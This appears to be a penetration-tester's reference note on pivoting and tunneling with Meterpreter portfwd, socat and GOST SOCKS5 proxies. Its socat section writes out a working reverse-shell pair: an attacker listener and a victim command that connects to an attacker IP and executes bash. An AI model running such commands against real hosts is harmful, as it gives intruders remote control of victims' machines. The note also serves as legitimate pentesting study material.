---
tags:
  - network
  - pivoting
  - tunneling
---
# Tunneling - Meterpreter portfwd, Socat & GOST

## Meterpreter `portfwd`
Forwards TCP connections through an existing Meterpreter session (similar to SSH port forwarding).
```text
meterpreter > portfwd add -l 3389 -p 3389 -r TARGET_HOST
```
- `-l` — Local port to listen on.
- `-p` — Remote port on the target.
- `-r` — Target host IP address.

## Socat
A bidirectional relay for port forwarding and fully interactive reverse shells.

### P2P Port Forwarding (on Jump Host)
```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```
- `lport` — Port opened on the host running `socat`.
- `redirect_ip` / `rport` — Destination IP and port where traffic is forwarded.

### Interactive Reverse Shell (TTY)
```bash
# Attacker
socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0

# Victim
socat TCP4:<attacker_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## GOST (GO Simple Tunnel)
Simplifies setting up HTTP/SOCKS5 proxies and chained tunnels. Unlike single-port forwarding, a **SOCKS5** tunnel lets you reach any IP and port accessible from the jump host through one connection.

```bash
# Standard SOCKS5 proxy
./gost -L socks://:1338

# Proxy with authentication
gost -L=admin:123456@localhost:8080

# Server & Client chaining
./gost -L socks://:1080
gost -L=:8080 -F=socks://server_ip:1080
```
- `-L` — Listen mode (acts as a server on the specified protocol and port).
- `-F` — Forward traffic through an upstream proxy.

## Related
- [[ICMP & Tunneling Tools (Socat, GOST)]]
- [[Pivoting - Core Concepts]]
- [[Meterpreter & Stagers]]